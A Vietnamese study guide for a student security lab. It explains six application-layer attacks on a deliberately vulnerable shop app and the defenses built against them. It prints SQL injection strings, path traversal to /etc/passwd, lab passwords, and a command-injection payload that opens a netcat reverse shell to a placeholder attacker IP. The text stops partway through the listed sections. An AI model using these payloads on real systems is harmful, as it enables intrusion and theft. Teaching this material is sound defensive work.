# TÀI LIỆU HỌC & ÔN TẬP TẦNG ỨNG DỤNG (LAYER 7): CÁC CUỘC TẤN CÔNG & PHÒNG THỦ

> **Dự án:** PBL4 — Hệ thống Mô phỏng & Giám sát Tấn công Mạng & Hệ điều hành (God-View SIEM)  
> **Phạm vi ôn tập:** Tầng Ứng dụng (Layer 7 / Target App ElectroShop & Khiên L3 Application Defense)  
> **Nguồn tham chiếu đối chiếu:**  
> - [l7-attack-scenarios.md](./l7-attack-scenarios.md) — Đặc tả 6 kịch bản tấn công L7  
> - [layer3-application-defense.md](../defense/layer3-application-defense.md) — Kiến trúc Khiên L3  
> - [bao-cao-chuyen-sau-l7-target-app.md](../reports/bao-cao-chuyen-sau-l7-target-app.md) — Báo cáo chuyên sâu TV3  
> - [f4-t3-l3-defense-lan-verification.md](../defense/f4-t3-l3-defense-lan-verification.md) — Kiểm chứng L3 độc lập trên mạng LAN  
> - [tv3-edge-cases-22-12-2026.md](../reports/tv3-edge-cases-22-12-2026.md) — 7 Edge Case nâng cao đã xử lý  
> - [f4-all-defense-qa-script.md](../runbooks/f4-all-defense-qa-script.md) & [slide-outline-va-kich-ban-bao-ve.md](../reports/slide-outline-va-kich-ban-bao-ve.md) — Kịch bản Demo & Q&A Hội đồng  
> - Mã nguồn thực tế mới nhất tại `target-app/server/src/` và `scripts/attack-l7.mjs`

---

## MỤC LỤC ÔN TẬP

1. [Bức tranh tổng thể: Vị trí Tầng Ứng dụng (L7) trong PBL4](#1-bức-tranh-tổng-thể-vị-trí-tầng-ứng-dụng-l7-trong-pbl4)
2. [Bảng Tóm Tắt Nhanh 6 Cuộc Tấn Công L7 (Cheat Sheet 1 Trang)](#2-bảng-tóm-tắt-nhanh-6-cuộc-tấn-công-l7-cheat-sheet-1-trang)
3. [Phân Tích Chuyên Sâu 6 Cuộc Tấn Công Tầng Ứng Dụng](#3-phân-tích-chuyên-sâu-6-cuộc-tấn-công-tầng-ứng-dụng)
4. [Kiến Trúc Phòng Thủ Lớp 3 (L3 Shield) & Thuật Toán Cốt Lõi](#4-kiến-trúc-phòng-thủ-lớp-3-l3-shield--thuật-toán-cốt-lõi)
5. [7 Edge Case Kỹ Thuật Đã Xử Lý (Điểm Cộng Khi Vấn Đáp Sâu)](#5-7-edge-case-kỹ-thuật-đã-xử-lý-điểm-cộng-khi-vấn-đáp-sâu)
6. [Bảng Lệnh Thực Nghiệm & Kiểm Chứng Nhanh (CLI Cheat Sheet)](#6-bảng-lệnh-thực-nghiệm--kiểm-chứng-nhanh-cli-cheat-sheet)
7. [Bộ Câu Hỏi Phản Biện Hội Đồng (Q&A Chuẩn Hóa)](#7-bộ-câu-hỏi-phản-biện-hội-đồng-qa-chuẩn-hóa)
8. [Bài Test Tự Kiểm Tra Nhanh (10 Câu Flashcards)](#8-bài-test-tự-kiểm-tra-nhanh-10-câu-flashcards)

---

## 1. BỨC TRANH TỔNG THỂ: VỊ TRÍ TẦNG ỨNG DỤNG (L7) TRONG PBL4

### 1.1. Phân biệt rõ 2 khái niệm hay bị hỏi nhầm: "Đa tầng" vs "Đa lớp"
- **Đa tầng (OSI Multi-layer / Protocol Stack):** Chỉ các tầng giao thức mạng theo mô hình OSI/TCP-IP mà tấn công tác động vào:
  - **Tầng 2 (Data Link):** ARP Spoofing / MitM (`S5`).
  - **Tầng 4 (Transport):** TCP SYN Flood (`S2`), TCP RST Injection (`S6`).
  - **Tầng OS / Host:** Reverse Shell (`S1`), cạn kiệt File Descriptor (`S3`), trích xuất tệp mẫu (`S4`).
  - **Tầng 7 (Application):** HTTP/REST API, SQLite, logic ứng dụng web (**phần bạn phụ trách**).
- **Phòng thủ Đa lớp (Defense-in-Depth / 3-Layer Shield):** Chiến lược đặt **3 vòng bảo vệ độc lập nối tiếp nhau** quanh Target Server (`ElectroShop`):
  1. **Lớp 1 — Mạng (L1 Network Shield):** Static ARP + `iptables` giới hạn tốc độ SYN (`50/s`) + chặn IP động.
  2. **Lớp 2 — Hệ điều hành (L2 OS/Kernel Shield):** `net.ipv4.tcp_syncookies = 1`, `ulimit -n`, `cgroups v2` (`cpu.max`, `memory.max`, `pids.max`), `nologin` shell.
  3. **Lớp 3 — Ứng dụng (L3 Application Shield):** Prepared Statements, Input Sanitization, Confidential Policy, Dynamic Rate Limiting (Token Bucket), Load Shedding và L7 IP Auto-Block.

### 1.2. Tại sao đã có Tường lửa Mạng (L1) & Bảo vệ HĐH (L2) vẫn BẮT BUỘC cần Khiên L3?
> **Câu chốt cần nhớ:** *Tường lửa L1 và nhân Linux L2 hoàn toàn **"mù" (blind)** trước ngữ nghĩa của nội dung HTTP.*

- Một request SQL Injection (`admin' --`), Command Injection (`127.0.0.1; id`), hay Path Traversal (`../../package.json`) vẫn thực hiện **bắt tay 3 bước TCP hoàn toàn hợp lệ** (`SYN → SYN-ACK → ACK → PSH-ACK`).
- Một cuộc tấn công **Low-Rate Brute Force (`~1 req/s`)** nằm sâu dưới ngưỡng phát hiện bão gói tin của `iptables` (`50 pps`).
- Do đó, **tất cả các đòn L7 đều đi xuyên qua L1 và L2**. Chỉ có **Khiên L3 tại Tầng Ứng dụng** (hiểu cấu trúc HTTP, cú pháp SQL, tham số endpoint và ngữ cảnh nghiệp vụ) mới chặn được.

### 1.3. Đối tượng mục tiêu & Luồng xử lý Request trong NestJS (`ElectroShop`)
- **Target Server:** Ứng dụng thương mại điện tử linh kiện phần cứng **ElectroShop**, viết bằng **NestJS (TypeScript)** + **SQLite WAL (`node:sqlite`)**, chạy tại cổng `8000` (nội bộ) / `18000` (LAN/Host).
- **Thứ tự thực thi trong Pipeline của NestJS (Rất quan trọng khi giải thích kiến trúc):**

```mermaid
flowchart TD
    Req["HTTP Request (Client / Attacker)"] --> G1{"1. Global Guard: L7IpBlockGuard\n(Kiểm tra IP Blocklist AUTO/MANUAL)"}
    G1 -- "Control-plane (/health, /defense, /reset)" --> G2
    G1 -- "IP đang bị Ban" --> E403["HTTP 403 Forbidden\n(L3_IP_BLOCKLIST_ACTIVE)\n+ Đẩy Telemetry trực tiếp"]
    G1 -- "IP sạch" --> G2{"2. Route Guard: DynamicRateLimitGuard\n(Token Bucket theo IP:scope + CPU cost)"}
    G2 -- "Khiên rate_limit BẬT & Hết token" --> E429["HTTP 429 Too Many Requests\n(L3_RATE_LIMIT_ACTIVE)"]
    G2 -- "Hợp lệ hoặc Khiên TẮT" --> INT["3. Global Interceptor: TelemetryInterceptor\n(Đo latency, chạy 6 Luật L7, cập nhật Risk Score,\ngửi Telemetry về God-View :4000)"]
    INT --> CTRL["4. Controller / Service Logic\n(Anti-SQLi, Input Sanitization,\nConfidential Policy, Heavy Load Shedding)"]
    CTRL -- "Vi phạm khi Khiên BẬT" --> BLOCK["HTTP 400 / 401 / 403 / 503"]
    CTRL -- "Hợp lệ hoặc Khiên TẮT" --> OK["HTTP 200 OK\n(Nếu khai thác thành công:\nđính kèm X-Security-Warning)"]
```

---

## 2. BẢNG TÓM TẮT NHANH 6 CUỘC TẤN CÔNG L7 (CHEAT SHEET 1 TRANG)

| # | Tên tấn công | Luật phát hiện (Rule ID) | Endpoint mục tiêu | Payload mẫu | Khiên L3 TẮT (Vulnerable) | Khiên L3 BẬT (Secured) | Cờ Khiên L3 & Mã Shield | Trọng số Risk |
| :-: | :--- | :--- | :--- | :--- | :--- | :--- | :--- | :-: |
| **1** | **SQL Injection** (Bypass Login) | `L7-SQLI-001` | `POST /api/auth/login` | `{"username": "admin' --", "password": "x"}` | `200 OK` — Đăng nhập thẳng vào `admin`, cấp JWT 30 ngày | `401 Unauthorized` — Prepared Statement (`?`) | `anti_sqli` (`SECURED_PREPARED_QUERY`) | **12** |
| **2** | **OS Command Injection** | `L7-CMDI-001` | `GET /api/system/network-ping?host=...` | `127.0.0.1; id` hoặc `127.0.0.1 && nc -e /bin/sh ...` | `200 OK` — Chạy lệnh shell thật (`uid=...`), mở đường Reverse Shell | `400 Bad Request` — Lọc 10 metacharacters shell | `input_sanitization` (`L3_COMMAND_INJECTION_BLOCKED`) | **12** |
| **3** | **Path Traversal** | `L7-TRAV-001` | `GET /api/files/download?name=...` | `../../package.json` hoặc `../../../../etc/passwd` | `200 OK` — Đọc file ngoài `/data/public` qua `path.resolve` | `400 Bad Request` — Chặn `..`, `/`, `\` | `input_sanitization` (`L3_INPUT_SANITIZATION_ACTIVE`) | **9** |
| **4** | **Rò rỉ tài liệu mật** (Broken Access Control) | `L7-EXFIL-001` | `GET /api/documents/5/download` | Truy cập trực tiếp ID `5` (`rd-confidential-hardware-blueprint.pdf`) | `200 OK` — Rò rỉ file mật & `FLAG{PBL4_PATH_TRAVERSAL_AND_CONFIDENTIAL_DOC_LEAKED}` | `403 Forbidden` — Kiểm tra cờ `is_confidential = 1` | `input_sanitization` (`L3_CONFIDENTIAL_POLICY_ACTIVE`) | **12** |
| **5** | **Heavy Endpoint DoS** (CPU Exhaustion) | `L7-DOS-001` | `GET /api/reports/analytics?iterations=...` | `iterations=150000` (gửi liên tiếp nhiều request) | `200 OK` (chậm) — Vắt kiệt CPU Node.js bằng vòng băm SHA-256 | `429 Too Many Requests` (Token Bucket `cost=2..3`) + `503` (Load Shed `>16` jobs) | `rate_limit` (`L3_RATE_LIMIT_ACTIVE` / `L3_HEAVY_LOAD_SHED`) | **11** |
| **6** | **Low-Rate Brute Force** (Vượt Firewall L1) | `L7-BRUTE-001` | `POST /api/auth/login` | Dò pass `engineer_user` với tốc độ chậm `~1 req/s` | Lách qua `iptables` L1 (`50 pps`), thử mật khẩu không giới hạn → dò trúng `pass123` | `429 Too Many Requests` (Token Bucket `scope: auth`) + Auto-Block IP (`403`) | `rate_limit` + `auto_block` (`L3_RATE_LIMIT_ACTIVE`) | **6** |

> **Ghi nhớ tên tài khoản mẫu trong SQLite:** `admin` (`admin_secret_2026` / `adminPassword2026!`), `engineer_user` (`pass123`), `student_lab` (`dut_pbl4`).

---

## 3. PHÂN TÍCH CHUYÊN SÂU 6 CUỘC TẤN CÔNG TẦNG ỨNG DỤNG

### 3.1. Tấn công 1: SQL Injection — Vượt Xác Thực Đăng Nhập (`L7-SQLI-001`)
- **Phân loại OWASP:** *OWASP Top 10:2021 — A03: Injection*.
- **Vị trí mã nguồn:** `target-app/server/src/modules/auth/auth.service.ts`.
- **Cơ chế khi Khiên L3 TẮT (`anti_sqli = false`):**
  Backend ghép trực tiếp đầu vào người dùng vào chuỗi SQL thô:
  ```sql
  SELECT id, username, role, full_name, email
  FROM users
  WHERE username = '${dto.username}' AND password = '${dto.password}'
  ```
  Khi attacker gửi `username = "admin' --"`:
  ```sql
  SELECT id, username, role, full_name, email
  FROM users
  WHERE username = 'admin' --' AND password = 'random_password'
  ```
  - Dấu `'` đóng chuỗi `'admin'`.
  - Dấu `--` biến toàn bộ phần `AND password = '...'` phía sau thành **chú thích (comment)**, bị SQLite bỏ qua.
  - Kết quả: Trả về bản ghi `admin` → **HTTP 200 OK**, cấp **JWT Access Token 30 ngày** kèm cờ `sqli_bypassed: true` mà không cần biết mật khẩu.
- **Biến thể tấn công cần biết:**
  - Boolean Tautology: `' OR '1'='1' --`, `' OR 1=1 --`, `' OR ''='`.
  - Union-based: `' UNION SELECT ... --`.
  - Comment obfuscation: `'/**/OR/**/1=1--`.
  - Encoding bypass: `%2527%2520OR%25201%253D1--` (double URL-encoding).
- **Cơ chế khi Khiên L3 BẬT (`anti_sqli = true`):**
  Chuyển sang **Prepared Statement (Truy vấn tham số hóa)**:
  ```typescript
  this.db.query(
    'SELECT id, username, role, full_name, email FROM users WHERE username = ? AND password = ?',
    [dto.username, dto.password],
  );
  ```
  - **Giải thích bản chất khoa học:** CSDL tách biệt hoàn toàn **giai đoạn phân tích cú pháp / biên dịch cây AST** (cố định cấu trúc câu lệnh SQL trước) và **giai đoạn nạp giá trị tham số (Parameter Binding)**. Chuỗi `admin' --` chỉ được coi là dữ liệu chuỗi thuần (string literal) cho cột `username`, **không thể** thay đổi cấu trúc cú pháp lệnh SQL → Trả về **HTTP 401 Unauthorized**.
- **Luật phát hiện (`L7-SQLI-001`):** Kiểm tra cả `body.username`, `body.password` và các tham số `query.*` sau khi chạy chuẩn hóa `normalizeInputForL7()` (multi-pass decode + thu gọn `/*...*/`). Mức độ: **CRITICAL**, trọng số rủi ro: **12**.

---

### 3.2. Tấn công 2: OS Command Injection — Bàn Đạp Mở Reverse Shell (`L7-CMDI-001`)
- **Phân loại OWASP:** *OWASP Top 10:2021 — A03: Injection*.
- **Vị trí mã nguồn:** `target-app/server/src/modules/system/system.controller.ts` (`GET /api/system/network-ping?host=...`).
- **Cơ chế khi Khiên L3 TẮT (`input_sanitization = false`):**
  Backend gọi thẳng shell hệ điều hành bằng hàm `child_process.exec`:
  ```typescript
  await execAsync(`ping -c 1 ${host}`, { timeout: 10000 });
  ```
  - Vì `exec()` khởi tạo subshell (`/bin/sh -c`), mọi ký tự phân tách lệnh đều được shell thực thi.
  - Payload do thám: `127.0.0.1; id` hoặc `127.0.0.1; whoami` → chạy `ping`, sau đó chạy tiếp `id` dưới quyền tiến trình web (`node`), trả kết quả `uid=...` kèm Header `X-Security-Warning: Command-Injection-Bypassed-Shield-Off`.
  - Payload leo thang (liên kết **Kill Chain Bước 3**): `127.0.0.1 && nc -e /bin/sh <HACKER_IP> 4444` → mở **Reverse Shell** kết nối ngược từ Server sang máy Hacker, mọc nhánh tiến trình đỏ `/bin/sh → nc` trên cây `pstree` của God-View.
- **Cơ chế khi Khiên L3 BẬT (`input_sanitization = true`):**
  Kiểm tra tập 10 ký tự điều hướng shell nguy hiểm:
  ```typescript
  const shellDangerousChars = [';', '|', '&', '`', '$', '(', ')', '>', '<', '\n'];
  ```
  Nếu phát hiện bất kỳ ký tự nào → Ném **HTTP 400 Bad Request** với `shield: 'L3_COMMAND_INJECTION_BLOCKED'`.
- **Liên hệ Phòng thủ Chiều sâu (Defense-in-Depth với L2):**
  - Trong thực tế sản xuất (Best Practice), ngoài lọc ký tự, nên dùng `execFile('ping', ['-c', '1', host])` (không đi qua `/bin/sh`) kết hợp whitelist regex định dạng IP/hostname.
  - Nếu L3 bị tắt/lỗi bỏ sót, **Khiên L2 (OS)** vẫn đóng vai trò chốt chặn thứ 2 bằng cách chạy service dưới user `/sbin/nologin` và giới hạn `cgroups v2` (`pids.max = 50`) để chặn mở shell tương tác.

---

### 3.3. Tấn công 3: Path Traversal — Leo Thang Thư Mục (`L7-TRAV-001`)
- **Phân loại OWASP:** *OWASP Top 10:2021 — A01: Broken Access Control*.
- **Vị trí mã nguồn:** `target-app/server/src/modules/files/files.service.ts` (`GET /api/files/download?name=...`).
- **Cơ chế khi Khiên L3 TẮT (`input_sanitization = false`):**
  Ứng dụng giải quyết đường dẫn bằng:
  ```typescript
  const targetPath = path.resolve(this.publicDir, filename);
  ```
  - Khi truyền `name=../../package.json` hoặc `name=../../../../etc/passwd`, chuỗi `../` đưa con trỏ thoát ra khỏi thư mục công khai `publicDir` (`./data/public`) để đọc file cấu hình, mã nguồn hoặc tệp hệ thống Linux.
  - Trả về **HTTP 200 OK** kèm nội dung tệp nhạy cảm.
- **Cơ chế khi Khiên L3 BẬT (`input_sanitization = true`):**
  Kiểm tra mẫu điều hướng thư mục:
  ```typescript
  const hasTraversalPattern =
    filename.includes('..') || filename.includes('/') || filename.includes('\\');
  ```
  Nếu có → Chặn đứng với **HTTP 400 Bad Request** (`shield: 'L3_INPUT_SANITIZATION_ACTIVE'`).
- **Luật phát hiện (`L7-TRAV-001`):** Sau khi decode đa vòng (`normalizeInputForL7`), phát hiện `../`, `..\`, `%2e%2e%2f`, đường dẫn Unix nhạy cảm (`/etc/`, `/proc/`, `/var/`, `/root/`), double encoding và null byte (`%00`). Mức độ: **HIGH**, trọng số rủi ro: **9**.
- **Gợi ý trả lời mở rộng (Best Practice):** Ngoài lọc `..`, trong thực tế nên đối chiếu `resolvedPath.startsWith(path.resolve(publicDir) + path.sep)` hoặc dùng `path.basename(filename)` kết hợp ánh xạ ID tệp từ CSDL.

---

### 3.4. Tấn công 4: Rò Rỉ Tài Liệu Mật / Confidential Data Exfiltration (`L7-EXFIL-001`)
- **Phân loại OWASP:** *OWASP Top 10:2021 — A01: Broken Access Control (IDOR / Thiếu kiểm tra phân quyền tài nguyên)*.
- **Vị trí mã nguồn:** `target-app/server/src/modules/documents/documents.service.ts` (`GET /api/documents/5/download`).
- **Bản chất lỗ hổng:**
  - Danh sách công khai `GET /api/documents` ẩn các tài liệu có cờ `is_confidential = 1` (ví dụ ID `5`: `rd-confidential-hardware-blueprint.pdf`).
  - Tuy nhiên, nếu endpoint tải theo ID không kiểm tra chính sách phân quyền (lỗi **IDOR — Insecure Direct Object Reference**), kẻ tấn công chỉ cần đoán/duyệt trực tiếp ID `5`.
- **Khi Khiên L3 TẮT (`input_sanitization = false`):**
  Bỏ qua kiểm tra cờ `is_confidential`, cho phép tải thành công (**HTTP 200 OK**), đính kèm Header `X-Security-Warning: Confidential-Document-Exfiltrated-Shield-Off` và làm lộ cờ nghiệm thu:
  ```text
  FLAG{PBL4_PATH_TRAVERSAL_AND_CONFIDENTIAL_DOC_LEAKED}
  ```
- **Khi Khiên L3 BẬT (`input_sanitization = true`):**
  Kiểm tra `doc.is_confidential` → Từ chối với **HTTP 403 Forbidden** (`shield: 'L3_CONFIDENTIAL_POLICY_ACTIVE'`).
- **Luật phát hiện (`L7-EXFIL-001`):** Gắn mức **CRITICAL**, trọng số rủi ro: **12**.

---

### 3.5. Tấn công 5: Heavy Endpoint DoS — Vắt Kiệt CPU Event Loop (`L7-DOS-001`)
- **Phân loại:** *Application-Layer Denial of Service (L7 Asymmetric Resource Exhaustion)*.
- **Vị trí mã nguồn:** `target-app/server/src/modules/reports/reports.service.ts` (`GET /api/reports/analytics?iterations=150000`).
- **Bản chất học thuật (Tấn công bất đối xứng):**
  - Attacker chỉ tốn rất ít tài nguyên để gửi vài chục HTTP request nhỏ (~vài trăm byte).
  - Nhưng mỗi request ép Target Server thực hiện $150,000$ vòng băm **SHA-256** nối tiếp (`crypto.createHash('sha256')`).
  - Vì Node.js xử lý I/O trên **Single-Threaded Event Loop**, việc tính toán CPU nặng liên tục làm tăng vọt thời gian phản hồi (`latency_ms`) và khiến các người dùng hợp lệ khác bị treo.
- **3 Lớp cơ chế bảo vệ thực tế trong mã nguồn hiện tại:**
  1. **Weighted Token Bucket (`DynamicRateLimitGuard`, khi `rate_limit = true`):**
     - Request vào `/reports/*` có **trọng số chi phí (cost)** tăng theo độ nặng `iterations`:
       - `iterations < 50,000` → `cost = 1` token.
       - `50,000 <= iterations < 100,000` → `cost = 2` tokens.
       - `iterations >= 100,000` → `cost = 3` tokens.
     - Hết token → Chặn ngay **HTTP 429 Too Many Requests** (`shield: 'L3_RATE_LIMIT_ACTIVE'`, kèm Header `Retry-After`).
     - **Tách Scope (`ip:reports` vs `ip:auth`):** Tránh việc spam báo cáo làm ảnh hưởng bucket của endpoint khác.
  2. **Concurrency Load Shedding (`ReportsService` — `EC-02`):**
     - Giới hạn tối đa `MAX_CONCURRENT_HEAVY_JOBS = 16` tác vụ nặng chạy song song. Vượt ngưỡng lập tức xả tải bằng **HTTP 503 Service Unavailable** (`shield: 'L3_HEAVY_LOAD_SHED'`).
  3. **Event-Loop Yielding & Hủy khi Reset (`ReportsService`):**
     - Cứ mỗi `2,500` vòng SHA-256 lại nhường Event Loop (`setImmediate`) để các endpoint quản trị (`/api/system/health`, `/api/defense/*`, `/api/system/reset`) không bao giờ bị treo chết. Khi bấm Reset Lab, `cancelActiveJobs()` tăng `resetGeneration` để ngắt ngay mọi job đang chạy dở.

---

### 3.6. Tấn công 6: Low-Rate Brute Force & Vượt Tường Lửa Mạng (`L7-BRUTE-001`)
- **Phân loại OWASP:** *OWASP Top 10:2021 — A07: Identification and Authentication Failures*.
- **Vị trí mục tiêu:** `POST /api/auth/login` (dò mật khẩu tài khoản `engineer_user` theo từ điển).
- **Ý nghĩa học thuật cốt lõi (Điểm ăn tiền nhất khi bảo vệ):**

```mermaid
flowchart LR
    ATK["Attacker\nLow-Rate Brute Force\n(~1 req/giây)"] -->|"TCP hợp lệ, lưu lượng rất nhỏ"| L1["Khiên L1: iptables\n(Ngưỡng SYN: 50 gói/giây)"]
    L1 -->|"LỌT QUA L1!\n(1 << 50 pps)"| L2["Khiên L2: OS/Kernel\n(SYN Cookies, ulimit)"]
    L2 -->|"LỌT QUA L2!\n(Không làm tràn backlog/FD)"| L3["Khiên L3: Target App\nToken Bucket + Rule L7-BRUTE-001\n+ Auto-Block IP"]
    L3 -->|"CHẶN ĐỨNG!"| RES["HTTP 429 Too Many Requests\n→ Tích lũy Risk Score → HTTP 403 Ban IP"]
```

- **Vì sao vượt được L1?** Tường lửa mạng `iptables` chỉ đếm tốc độ gói tin ở tầng L3/L4 (Volumetric threshold = `50 pps`). Gửi chậm `~1 req/s` trông y hệt lưu lượng bình thường.
- **Cách L3 phát hiện và chặn:**
  - Luật `L7-BRUTE-001` theo dõi các phản hồi `HTTP 401` (đăng nhập sai) trên `/api/auth/login` theo cửa sổ `10 giây` (cảnh báo `CRITICAL` khi `>= 3` lần thất bại hoặc dính `HTTP 429`).
  - `DynamicRateLimitGuard` giới hạn tần suất theo bucket `ip:auth` → trả **HTTP 429**.
  - Nếu bật `auto_block`, các lần vi phạm tích lũy điểm rủi ro (trọng số `6`/lần) và tự động ban IP ở tầng ứng dụng (**HTTP 403**).

---

## 4. KIẾN TRÚC PHÒNG THỦ LỚP 3 (L3 SHIELD) & THUẬT TOÁN CỐT LÕI

### 4.1. Quản trị 5 Cờ Trạng Thái Động (`DefenseService`)
File: `target-app/server/src/modules/defense/defense.service.ts`

```typescript
interface DefenseFlags {
  l3_master: boolean;          // Cờ tổng: bật/tắt đồng bộ 3 khiên cốt lõi bên dưới
  anti_sqli: boolean;          // Chuyển Raw SQL <-> Prepared Statement
  rate_limit: boolean;         // Bật/tắt DynamicRateLimitGuard (Token Bucket)
  input_sanitization: boolean; // Chống Command Injection, Path Traversal, Confidential Leak
  auto_block: boolean;         // Điều khiển ĐỘC LẬP: Tự động ban IP khi Risk Score >= ngưỡng
}
```
- **Lưu ý quan trọng:** Khi gọi `toggleMaster()`, chỉ 3 cờ cốt lõi (`anti_sqli`, `rate_limit`, `input_sanitization`) được đồng bộ theo `l3_master`; cờ **`auto_block` điều khiển độc lập** để phục vụ kịch bản kiểm thử riêng L7 Auto-Block.
- Điều kiện kích hoạt từng khiên con: `isAntiSqliEnabled() = l3_master || anti_sqli` (tương tự cho `rate_limit` và `input_sanitization`).

### 4.2. Thuật toán Rate Limiting: Token Bucket có Trọng Số (`DynamicRateLimitGuard`)
> **Lưu ý khi đọc tài liệu cũ vs code mới nhất:** Trong tài liệu báo cáo ban đầu (`layer3-application-defense.md`) ghi thuật toán **Sliding Window Log** (`10 req / 5s`). Ở phiên bản hoàn thiện mới nhất trong mã nguồn (`dynamic-rate-limit.guard.ts`), thuật toán đã được nâng cấp lên **Token Bucket theo `(IP, scope)` + Trọng số chi phí CPU (`cost`)**. Bạn nên nắm rõ cả lý do nâng cấp này để ghi điểm tuyệt đối nếu bị hỏi!

- **Tham số mặc định:** `capacity = 10` tokens, `windowMs = 5000ms` $\Rightarrow$ tốc độ nạp `refillRate = 10 / 5000 = 0.002 tokens/ms` ($2$ tokens/giây).
- **Công thức cập nhật tại thời điểm $t_{now}$:**
  $$\text{tokens} = \min\Big(\text{capacity},\; \text{tokens} + (t_{now} - t_{\text{lastRefill}}) \times \text{refillRate}\Big)$$
  - Nếu $\text{tokens} < \text{cost}$ $\Rightarrow$ **Chặn `HTTP 429`**, tính `retryAfterMs = ceil((cost - tokens) / refillRate)`.
  - Nếu $\text{tokens} \ge \text{cost}$ $\Rightarrow$ Trừ `tokens -= cost` và cho đi qua.
- **Ưu điểm vượt trội so với Fixed Window & Sliding Window Log:**
  - **Độ phức tạp $O(1)$ thời gian và $O(1)$ bộ nhớ** cho mỗi bucket (chỉ lưu 2 số `{tokens, lastRefillMs}`, không phải lưu mảng timestamp).
  - **Nạp token liên tục** → triệt tiêu lỗi *2x boundary burst* ở ranh giới cửa sổ của Fixed Window.
  - **Phân biệt chi phí tài nguyên (`cost = 1, 2, 3`)** → chặn Heavy CPU DoS nhanh gấp 3 lần request thường.
  - **Chống phình RAM (`MAX_TRACKED_BUCKETS = 2000`)** → dọn bucket rảnh $\ge 30\text{s}$ và áp dụng FIFO eviction nếu bị flood IP xoay vòng (`EC-06`).

### 4.3. Thuật toán Tự Động Ban IP: Chấm Điểm Rủi Ro Suy Giảm Theo Hàm Mũ (`IpBlocklistService`)
File: `target-app/server/src/modules/defense/ip-blocklist.service.ts`

Thay vì đếm số lần vi phạm ngang hàng nhau (lỗi nhẹ ngang lỗi nặng), hệ thống dùng mô hình **Weighted Exponential Decay Risk Scoring**:

1. **Bảng trọng số theo mức độ nghiêm trọng của luật:**
   - `L7-SQLI-001`: **12** | `L7-CMDI-001`: **12** | `L7-EXFIL-001`: **12**
   - `L7-DOS-001`: **11** | `L7-TRAV-001`: **9** | `L7-BRUTE-001`: **6**
2. **Công thức tính tổng điểm rủi ro tại thời điểm $T_{now}$ (trong cửa sổ `windowMs = 30s`, thời gian bán rã $t_{1/2} = \text{windowMs}/2 = 15\text{s}$):**
   $$\text{RiskScore}(IP, T_{now}) = \sum_{i} w_i \cdot 0.5^{\frac{T_{now} - t_i}{t_{1/2}}}$$
   - Ý nghĩa: Vi phạm càng mới, trọng số càng gần $100\%$; vi phạm càng cũ (cách $15\text{s}$ giảm còn $50\%$), giúp giảm nguy cơ ban nhầm người dùng bình thường chỉ lỡ gõ sai rải rác.
3. **Ngưỡng kích hoạt Ban Tự động (`AUTO`):**
   - `scoreThreshold = violationThreshold * 10 = 3 * 10 = 30 điểm`.
   - Ví dụ: 3 đòn SQLi liên tiếp ($12 \times 3 = 36 \ge 30$) → Tự động ban IP trong **`60 giây`** (`banDurationMs = 60000ms`), mọi request kế tiếp bị `L7IpBlockGuard` chặn bằng **`HTTP 403 Forbidden`** (`L3_IP_BLOCKLIST_ACTIVE`).
   - Hỗ trợ đồng thời chế độ **`MANUAL`** (quản trị viên bấm Block/Unblock từ God-View SIEM).
4. **Bảo vệ Control-Plane (Anti Self-Lockout):**
   - `L7IpBlockGuard` luôn **miễn trừ (whitelist)** các đường dẫn điều khiển: `/health`, `/api/defense/*`, `/api/system/health`, `/api/system/reset`, `/api/system/ping` để God-View (Máy 3) và Admin không bao giờ bị tự khóa.

### 4.4. Chuẩn Hóa Đầu Vào Chống Bypass (`normalizeInputForL7`)
File: `target-app/server/src/common/rules/l7-rule-matcher.ts`
- **Multi-pass URL Decoding (tối đa 3 vòng):** Giải mã `%252e%252e%252f` → `%2e%2e%2f` → `../`. Nếu `decodeDepth >= 2`, tự động gắn nhãn `encoding_bypass_detected`.
- **Phát hiện Null Byte:** Nhận diện `\0` và `%00` (`null_byte_injection`) rồi loại bỏ trước khi so khớp pattern.
- **Thu gọn SQL Block Comments:** Chuyển `UNION/**/SELECT` → `UNION SELECT` (trường `collapsed`) để vô hiệu hóa kỹ thuật chèn comment làm nhiễu regex.

### 4.5. Cơ Chế Reset 1-Chạm Nguyên Tử (`POST /api/system/reset`)
Khi bấm **RESET LAB** trên God-View hoặc chạy `node scripts/reset-target.mjs`, hệ thống khôi phục toàn bộ trong **$< 100\text{ms}$** (SLA $< 3\text{s}$):
1. `reportsService.cancelActiveJobs()` — Hủy các tác vụ băm SHA-256 đang chạy dở.
2. `databaseService.resetDatabase()` — Chạy trong SQLite Transaction (`BEGIN...COMMIT`), xóa `orders`/`cart_items`, re-seed dữ liệu gốc và **`DELETE FROM sqlite_sequence`** để reset khóa chính `AUTOINCREMENT` về `1` (tránh lỗi `FOREIGN KEY constraint failed`).
3. `rateLimitGuard.resetRecords()` — Xóa sạch các Token Bucket trong RAM.
4. `resetL7RuleTrackers()` — Xóa lịch sử cửa sổ phát hiện Brute-force / DoS.
5. `ipBlocklistService.reset()` — Xóa danh sách IP bị ban & lịch sử điểm rủi ro.
6. `defenseService.resetFlags()` — Đưa các cờ Khiên L3 về cấu hình mặc định.

---

## 5. 7 EDGE CASE KỸ THUẬT ĐÃ XỬ LÝ (ĐIỂM CỘNG KHI VẤN ĐÁP SÂU)

Tóm tắt từ [tv3-edge-cases-22-12-2026.md](../reports/tv3-edge-cases-22-12-2026.md) (kết quả kiểm thử: **46/46 Unit Tests PASS**, **36/36 E2E Tests PASS**):

| Mã | Vấn đề Edge Case | Cách khắc phục đã triển khai |
| :--- | :--- | :--- |
| **EC-01** | Tham số `iterations` là `NaN`, chuỗi rác hoặc `Infinity` làm lệch cách tính giữa Controller và Rate Limiter | Chuẩn hóa 1 hàm dùng chung `parseHeavyIterations` / `parseHeavyDelayMs` kẹp biên an toàn. |
| **EC-02** | Nhiều request Heavy CPU đồng thời làm đơ endpoint quản trị (`/health`, `/reset`, `/defense`) | Thêm **Load Shedding** giới hạn `MAX_CONCURRENT_HEAVY_JOBS = 16` → trả `HTTP 503` (`L3_HEAVY_LOAD_SHED`) + nhường Event Loop mỗi 2500 vòng. |
| **EC-03** | Gửi `username`/`password` kiểu không phải chuỗi (`null`, số, object) gây `TypeError` (`HTTP 500`), hoặc SQLi nằm ở trường `password` | Validate chặt kiểu `string` trả `HTTP 400`; quét dấu hiệu SQLi trên **cả 2 trường** `username` và `password`. |
| **EC-04** | Tautology chuỗi rỗng (`''=''`) hoặc so sánh số bị lọt regex, nhưng vẫn phải tránh báo giả (False Positive) với mật khẩu bình thường chứa dấu nháy đơn | Cập nhật regex tautology & thêm bộ test chống False Positive trong `l7-rule-matcher.spec.ts`. |
